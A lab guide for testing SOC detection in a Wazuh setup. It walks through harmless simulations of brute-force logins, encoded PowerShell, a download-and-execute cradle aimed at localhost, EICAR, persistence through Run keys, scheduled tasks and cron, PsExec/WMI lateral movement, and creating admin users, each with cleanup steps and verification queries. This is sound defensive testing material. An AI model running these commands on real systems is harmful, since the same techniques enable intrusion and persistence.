# 🎯 Attack Simulation Guide

This guide provides safe attack simulations to test your SOC detection capabilities. **Only perform these tests in isolated lab environments.**

---

## ⚠️ Important Warning

```
╔══════════════════════════════════════════════════════════════════════════════╗
║  WARNING: These simulations should ONLY be performed in isolated lab         ║
║  environments. NEVER run these commands on production systems or             ║
║  networks you don't own. Unauthorized access to computer systems is illegal. ║
╚══════════════════════════════════════════════════════════════════════════════╝
```

---

## 📋 Table of Contents

- [Simulation 1: Brute Force Attack](#simulation-1-brute-force-attack)
- [Simulation 2: Suspicious PowerShell](#simulation-2-suspicious-powershell)
- [Simulation 3: EICAR Malware Test](#simulation-3-eicar-malware-test)
- [Simulation 4: Persistence Mechanisms](#simulation-4-persistence-mechanisms)
- [Simulation 5: Privilege Escalation](#simulation-5-privilege-escalation)
- [Simulation 6: Lateral Movement](#simulation-6-lateral-movement)
- [Simulation 7: New User Creation](#simulation-7-new-user-creation)
- [Simulation 8: Service Installation](#simulation-8-service-installation)
- [Verifying Detections](#verifying-detections)

---

## Simulation 1: Brute Force Attack

### Objective
Test detection of multiple failed authentication attempts.

### Windows Testing

```powershell
# Simulate failed logins (run 5+ times)
# This will prompt for password - enter wrong password each time
runas /user:fakeuser cmd

# Alternative: Use net use with wrong credentials
net use \\localhost\c$ /user:invaliduser wrongpassword
```

### Linux Testing

```bash
# From attack box or locally
# Attempt SSH with invalid user (multiple times)
for i in {1..6}; do
    ssh fakeuser@192.168.1.102 2>/dev/null
    sleep 1
done

# Or with password attempts
for i in {1..6}; do
    sshpass -p 'wrongpassword' ssh testuser@192.168.1.102 2>/dev/null
    sleep 1
done
```

### Expected Alerts
- Rule 100100: Windows brute force detected
- Rule 100110: Linux SSH brute force
- Alert Level: 10-12

### Verification Query
```kql
rule.groups: brute_force AND @timestamp >= now-1h
```

---

## Simulation 2: Suspicious PowerShell

### Objective
Test detection of malicious PowerShell techniques.

### Test 1: Encoded Command
```powershell
# This encodes "Write-Host Test" - completely harmless
$command = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Host "Detection Test"'))
powershell -enc $command
```

### Test 2: Download Cradle (Safe)
```powershell
# This won't actually download anything harmful - just tests detection
# Use a URL that doesn't exist or localhost
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://localhost:8888/test.ps1')"
```

### Test 3: Execution Policy Bypass
```powershell
powershell -ExecutionPolicy Bypass -Command "Write-Host 'Policy Bypass Test'"
```

### Test 4: Hidden Window
```powershell
powershell -WindowStyle Hidden -Command "Get-Process | Out-Null"
```

### Test 5: Base64 in Script
```powershell
# Create a test script
$script = @"
`$encoded = [Convert]::FromBase64String('VGVzdA==')
Write-Host "Base64 test complete"
"@
$script | powershell -
```

### Expected Alerts
- Rule 100200: Encoded command
- Rule 100210: Download cradle
- Rule 100230: Execution policy bypass
- Alert Level: 8-14

### Verification Query
```kql
rule.groups: powershell AND @timestamp >= now-1h
```

---

## Simulation 3: EICAR Malware Test

### Objective
Test antivirus detection and alerting.

### Windows Testing
```powershell
# Create EICAR test file
# This is a standard AV test file - NOT malware
$eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
Set-Content -Path "$env:TEMP\eicar-test.txt" -Value $eicar

# Windows Defender should immediately detect and quarantine
# Check: Windows Security > Virus & threat protection > Protection history
```

### Linux Testing
```bash
# Create EICAR test file
echo 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > /tmp/eicar-test.txt

# If ClamAV is installed:
clamscan /tmp/eicar-test.txt

# Cleanup
rm /tmp/eicar-test.txt
```

### Expected Alerts
- Rule 100600: EICAR test file detected
- Rule 100610: Windows Defender threat detected
- Alert Level: 8-12

### Verification Query
```kql
(rule.groups: malware OR rule.groups: eicar OR rule.groups: antivirus) AND @timestamp >= now-1h
```

---

## Simulation 4: Persistence Mechanisms

### Objective
Test detection of persistence techniques.

### Test 1: Registry Run Key
```powershell
# Add a harmless Run key entry
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TestPersistence /t REG_SZ /d "calc.exe" /f

# Verify it was added
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TestPersistence

# Cleanup - IMPORTANT
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TestPersistence /f
```

### Test 2: Startup Folder
```powershell
# Create a test file in startup folder
$startupPath = [Environment]::GetFolderPath('Startup')
echo "Test file" > "$startupPath\test-persistence.txt"

# Verify
Get-ChildItem $startupPath

# Cleanup - IMPORTANT
Remove-Item "$startupPath\test-persistence.txt"
```

### Test 3: Scheduled Task
```powershell
# Create a harmless scheduled task
schtasks /create /tn "TestPersistence" /tr "calc.exe" /sc onlogon /ru "%USERNAME%"

# Verify
schtasks /query /tn "TestPersistence"

# Cleanup - IMPORTANT
schtasks /delete /tn "TestPersistence" /f
```

### Linux Persistence Test
```bash
# Add to crontab (test)
(crontab -l 2>/dev/null; echo "# Test persistence entry - remove after testing") | crontab -

# View crontab
crontab -l

# Cleanup
crontab -l | grep -v "Test persistence" | crontab -
```

### Expected Alerts
- Rule 100400: Registry Run key modified
- Rule 100420: Startup folder file added
- Rule 100431: Scheduled task created
- Alert Level: 10-12

### Verification Query
```kql
rule.groups: persistence AND @timestamp >= now-1h
```

---

## Simulation 5: Privilege Escalation

### Objective
Test detection of privilege escalation attempts.

### Windows Testing
```powershell
# Attempt to use runas
runas /user:administrator cmd
# Enter wrong password to generate failed event

# Check sensitive privilege usage (requires audit policy enabled)
# This generates Event ID 4673
whoami /priv
```

### Linux Testing
```bash
# Failed sudo attempt (wrong password)
sudo -k  # Clear cached credentials
sudo whoami
# Enter wrong password

# Multiple failed attempts
for i in {1..3}; do
    echo "wrongpassword" | sudo -S whoami 2>/dev/null
    sleep 1
done

# Su to root (with wrong password)
su - root
# Enter wrong password
```

### Expected Alerts
- Rule 100322: Failed sudo attempt
- Rule 100323: Multiple failed sudo attempts
- Rule 100332: Runas execution
- Alert Level: 8-12

### Verification Query
```kql
rule.groups: privilege_escalation AND @timestamp >= now-1h
```

---

## Simulation 6: Lateral Movement

### Objective
Test detection of lateral movement techniques.

### Windows Testing

**Net Use to Admin Share:**
```powershell
# Attempt connection to admin share (will fail without creds)
net use \\localhost\c$ /user:fakeadmin wrongpassword

# List shares
net view \\localhost
```

**PsExec Simulation:**
```powershell
# If you have PsExec (download from Sysinternals):
# This executes locally - safe test
psexec.exe \\localhost cmd /c "echo Lateral Movement Test"
```

**WMI Test:**
```powershell
# Local WMI command (safe)
wmic process list brief

# This simulates remote execution pattern
wmic process call create "notepad.exe"
# Close notepad after test
```

**Remote Scheduled Task (local test):**
```powershell
schtasks /create /s localhost /tn "LateralTest" /tr "calc.exe" /sc once /st 23:59

# Cleanup
schtasks /delete /tn "LateralTest" /f
```

### Expected Alerts
- Rule 100500: PsExec service installed
- Rule 100510: WMI remote execution
- Rule 100540: Admin share access
- Alert Level: 8-12

### Verification Query
```kql
rule.groups: lateral_movement AND @timestamp >= now-1h
```

---

## Simulation 7: New User Creation

### Objective
Test detection of new account creation.

### Windows Testing
```powershell
# Create test user
net user TestUser P@ssw0rd123! /add

# Add to admin group (generates high severity alert)
net localgroup Administrators TestUser /add

# Verify
net user TestUser

# Cleanup - IMPORTANT
net user TestUser /delete
```

### Linux Testing
```bash
# Create test user
sudo useradd -m testuser

# Set password
echo "testuser:P@ssw0rd123!" | sudo chpasswd

# Add to sudo group (high severity)
sudo usermod -aG sudo testuser

# Verify
id testuser

# Cleanup - IMPORTANT
sudo userdel -r testuser
```

### Expected Alerts
- Rule 100700: Windows user created
- Rule 100702: User added to Administrators
- Rule 100710: Linux user created
- Rule 100712: User added to sudo group
- Alert Level: 10-14

### Verification Query
```kql
rule.groups: account_creation AND @timestamp >= now-1h
```

---

## Simulation 8: Service Installation

### Objective
Test detection of new service creation.

### Windows Testing
```powershell
# Create a test service (safe - uses calc.exe)
sc create TestService binpath= "C:\Windows\System32\calc.exe" start= demand

# Query the service
sc query TestService

# Start the service (will fail - calc isn't a service)
sc start TestService

# Cleanup - IMPORTANT
sc delete TestService
```

### Suspicious Service Test
```powershell
# Create service with suspicious path (for testing only!)
sc create SuspiciousTest binpath= "cmd.exe /c calc.exe" start= demand

# Cleanup immediately
sc delete SuspiciousTest
```

### Linux Testing
```bash
# Create a test systemd service file
sudo tee /etc/systemd/system/testservice.service << 'EOF'
[Unit]
Description=Test Service for SOC Lab

[Service]
ExecStart=/bin/echo "Test service"
Type=oneshot

[Install]
WantedBy=multi-user.target
EOF

# Reload and check
sudo systemctl daemon-reload
sudo systemctl status testservice

# Cleanup - IMPORTANT
sudo rm /etc/systemd/system/testservice.service
sudo systemctl daemon-reload
```

### Expected Alerts
- Rule 100800: New Windows service installed
- Rule 100801: Service with suspicious path
- Rule 100830: New systemd service created
- Alert Level: 8-14

### Verification Query
```kql
rule.groups: service AND @timestamp >= now-1h
```

---

## Verifying Detections

### Wazuh Dashboard

1. **Open Dashboard**: `https://YOUR_WAZUH_IP`
2. **Navigate to**: Security Events
3. **Filter by time**: Last 1 hour
4. **Search**: Use the queries provided above

### Check Specific Rules

```kql
# Check specific rule IDs
rule.id: 100100 OR rule.id: 100200 OR rule.id: 100400

# Check by MITRE technique
rule.mitre.id: T1110 OR rule.mitre.id: T1059.001
```

### Command Line Verification

On Wazuh server:
```bash
# View recent alerts
sudo tail -f /var/ossec/logs/alerts/alerts.json | jq '.rule.description'

# Search for specific rule
sudo grep "100100" /var/ossec/logs/alerts/alerts.json | tail -5 | jq .
```

---

## Cleanup Checklist

After testing, ensure you've cleaned up:

- [ ] Deleted test registry keys
- [ ] Removed startup folder files
- [ ] Deleted scheduled tasks
- [ ] Removed test users
- [ ] Deleted test services
- [ ] Removed EICAR test files
- [ ] Cleared crontab test entries

---

## Documentation Template

For each simulation, document:

```markdown
## Simulation: [Name]
**Date**: YYYY-MM-DD
**Tester**: [Name]

### Test Performed
[Description of test]

### Commands Run
```
[Commands]
```

### Expected Alert
- Rule ID: 
- Level: 
- Description: 

### Actual Result
- [ ] Alert generated
- [ ] Alert NOT generated

### Notes
[Any observations]
```

---

## Next Steps

1. ➡️ Run each simulation and verify detection
2. ➡️ Document results in incident reports
3. ➡️ Tune rules based on false positives/negatives
4. ➡️ Explore [Atomic Red Team](atomic_red_team_notes.md) for more tests

